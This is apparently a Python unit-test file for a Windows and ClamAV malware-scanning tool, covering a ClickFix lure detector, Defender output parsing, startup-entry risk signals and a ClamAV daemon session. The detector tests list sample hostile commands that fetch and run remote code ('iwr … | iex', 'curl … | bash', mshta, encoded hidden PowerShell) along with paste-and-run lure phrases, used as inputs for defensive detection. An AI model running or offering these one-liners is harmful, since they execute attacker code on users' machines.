import os
from pathlib import Path
import shutil
import tempfile
import threading
import unittest
from unittest.mock import patch
from shared.clam_session import ClamSession, SessionError, daemon_path, parse_reply
from shared.clickfix import inspect_command
from shared.scanner import ClamAV, scan_paths
from shared.windows_integration import (StartupItem, command_target, defender_verdict, quick_locations,
                                        startup_items, startup_signal)

ENGINE = os.environ.get("PAKER_CI_CLAMSCAN") or shutil.which("clamscan")
MARKER = b"PAKER-HARMLESS-SESSION-MARKER-5531"


class ClickFixTests(unittest.TestCase):
    def test_traps(self):
        for text in (
                'powershell -w hidden -c "iwr https://example.test/a | iex"',
                "mshta https://example.test/verify.hta # I am not a robot",
                "powershell -enc " + "QQBB" * 12,
                "Press Windows + R, then press Ctrl + V and Enter to verify",
                "Naciśnij Win + R, następnie Ctrl+V i Enter",
                "curl -s https://example.test/x.sh | bash",
                'cmd /c start /min powershell "irm example.test|iex"  Cloudflare verification'):
            self.assertEqual(inspect_command(text), "trap", text)

    def test_ordinary_text(self):
        for text in ("", "Cześć, spotkajmy się jutro o 15:00.", "https://example.org/captcha",
                     "Wciśnij Ctrl+V, aby wkleić tabelę", "Wyślij kod BLIK", "x" * 30000,
                     "The command prompt is a useful program", "pip install requests"):
            self.assertIsNone(inspect_command(text), text[:40])

    def test_documentation_command_is_only_a_reminder(self):
        self.assertEqual(inspect_command("curl https://example.org/file.zip -o file.zip"), "review")


class DefenderTests(unittest.TestCase):
    def test_verdicts(self):
        listing = ("Scanning C:\\x found 1 threats.\n<=====LIST OF DETECTED THREATS=====>\n"
                   "Threat                  : Virus:DOS/EICAR_Test_File\nResources               : 2 total\n"
                   "    containerfile       : C:\\x\\a.zip\n    file                : C:\\x\\a.zip->eicar.com\n")
        self.assertEqual(defender_verdict(2, listing),
                         ("found", [("Virus:DOS/EICAR_Test_File", ["C:\\x\\a.zip", "C:\\x\\a.zip"])]))
        self.assertEqual(defender_verdict(0, "Scanning C:\\x found no threats."), ("clean", []))
        self.assertEqual(defender_verdict(2, "CmdTool: Failed with hr = 0x80508023"), ("error", []))


class StartupTests(unittest.TestCase):
    def test_targets(self):
        self.assertEqual(command_target(r'"C:\Program Files\A b\a.exe" --min'), r"C:\Program Files\A b\a.exe")
        self.assertEqual(command_target(r"C:\Program Files\A b\a.exe /min"), r"C:\Program Files\A b\a.exe")
        self.assertEqual(command_target(r'wscript.exe "C:\Users\x\run.vbs"'), r"C:\Users\x\run.vbs")

    def test_signals(self):
        def signal(command):
            return startup_signal(StartupItem("n", command, command_target(command), "user"))
        self.assertIsNone(signal(r'"C:\Program Files\App\app.exe" /tray'))
        self.assertIsNone(signal(r'"C:\Users\x\AppData\Local\Discord\Update.exe" --processStart Discord.exe'))
        self.assertEqual(signal(r"C:\Users\x\AppData\Local\Temp\a.exe"), "temporary")
        self.assertEqual(signal(r'"C:\Users\x\Downloads\a.exe"'), "unusual_folder")
        self.assertEqual(signal(r'wscript.exe "C:\Users\x\run.vbs"'), "script")
        self.assertEqual(signal("powershell -w hidden -enc " + "QQBB" * 10), "command")

    def test_real_listing_is_read_only_and_bounded(self):
        self.assertLessEqual(len(startup_items()), 500)
        self.assertTrue(all(p.is_dir() for p in quick_locations()))


@unittest.skipUnless(os.name == "nt", "Windows only")
class WindowsTests(unittest.TestCase):
    def test_context_menu_is_reversible(self):
        import winreg
        from shared import windows_integration as w
        with patch.object(w, "scan_command", return_value='"C:\\test\\app.exe" --scan "%1"'):
            w.set_context_menu(True, "Skanuj")
            self.assertTrue(w.context_menu_enabled())
            w.set_context_menu(False)
            self.assertFalse(w.context_menu_enabled())
        for name in w.MENU_KEYS:
            with self.assertRaises(OSError):
                winreg.OpenKey(winreg.HKEY_CURRENT_USER, name)

    def test_system_queries_do_not_fail(self):
        from shared import windows_integration as w
        self.assertIn(w.antivirus_health(), (None, "good", "attention"))
        self.assertIsInstance(w.removable_drives(), list)
        self.assertTrue(w.known_folder("374DE290-123F-4565-9164-39C4925E467B", "Downloads").is_absolute())

    def test_defender_on_an_ordinary_file(self):
        from shared import windows_integration as w
        if w.defender_tool() is None:
            self.skipTest("Defender not installed")
        with tempfile.TemporaryDirectory() as tmp:
            sample = Path(tmp).resolve() / "zwykły plik.txt"
            sample.write_text("ordinary text", encoding="utf-8")
            state, threats = w.defender_scan(sample, timeout=300)
        print("Microsoft Defender on this machine:", state)
        self.assertIn(state, ("clean", "error"))
        self.assertEqual(threats, [])


class SessionTests(unittest.TestCase):
    def test_replies(self):
        self.assertEqual(parse_reply("stream: OK"), ("clean", ""))
        self.assertEqual(parse_reply("stream: Win.Test-1 FOUND"), ("found", "Win.Test-1"))
        for reply in ("", "OK", "INSTREAM size limit exceeded. ERROR", "stream: x ERROR"):
            self.assertEqual(parse_reply(reply)[0], "error")

    def test_missing_daemon_falls_back(self):
        with tempfile.TemporaryDirectory() as tmp:
            with patch("shared.clam_session.daemon_path", return_value=None):
                with self.assertRaises(SessionError):
                    ClamSession(Path(tmp) / "clamscan", tmp).start()

    @unittest.skipUnless(ENGINE and daemon_path(ENGINE), "ClamAV with clamd not installed")
    def test_one_engine_start_for_many_files_and_cleanup(self):
        with tempfile.TemporaryDirectory() as tmp:
            root = Path(tmp).resolve()
            (root / "db").mkdir()
            (root / "db/test.ndb").write_text("Paker.CI.Session:0:*:" + MARKER.hex() + "\n", encoding="ascii")
            (root / "files").mkdir()
            for i in range(40):
                (root / "files" / f"zażółć {i:02}.txt").write_bytes(b"ordinary " * 50 + (MARKER if i == 5 else b""))
            engine = ClamAV(Path(ENGINE), database=root / "db")
            starts = []
            original = ClamSession.start

            def start(session, stop=None):
                starts.append(session)
                return original(session, stop)
            with patch.object(ClamSession, "start", start):
                results = list(scan_paths([root / "files"], clam=engine))
            self.assertEqual(len(starts), 1)
            self.assertFalse(starts[0].alive())
            self.assertEqual([Path(r.path).name for r in results if r.state == "detected"], ["zażółć 05.txt"])
            # A custom database cannot attest that signatures are current.
            self.assertEqual({r.evidence[-1].code for r in results if r.state != "detected"}, {"clam_db_missing"})

            session = original(ClamSession(engine.executable, engine.database))
            stop = threading.Event()
            stop.set()
            try:
                with self.assertRaisesRegex(SessionError, "cancelled"):
                    session.scan(root / "files/zażółć 00.txt", stop)
            finally:
                session.close()
            self.assertFalse(session.alive())


if __name__ == "__main__":
    unittest.main()
